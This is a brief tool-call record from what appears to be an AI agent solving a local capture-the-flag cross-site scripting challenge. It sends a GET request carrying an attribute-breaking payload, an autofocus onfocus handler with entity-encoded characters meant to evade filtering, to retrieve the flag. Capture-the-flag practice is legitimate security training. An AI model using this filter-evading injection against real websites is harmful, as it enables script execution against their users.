# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"发送经 PhantomJS 验证的 onfocus payload，触发判定器返回成功分支与 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Congratulations","max-body-size":2000,"method":"GET","query":{"name":"x\" autofocus onfocus=\"alert\u0026#40;\u0026#39;XSS\u0026#39;\u0026#41;\" x=\""},"regexp-match":"flag\\{|Congratulations|Oops","save-packet":true,"timeout":25,"url":"http://127.0.0.1:33076/page"},"identifier":"final_flag_request"}
```

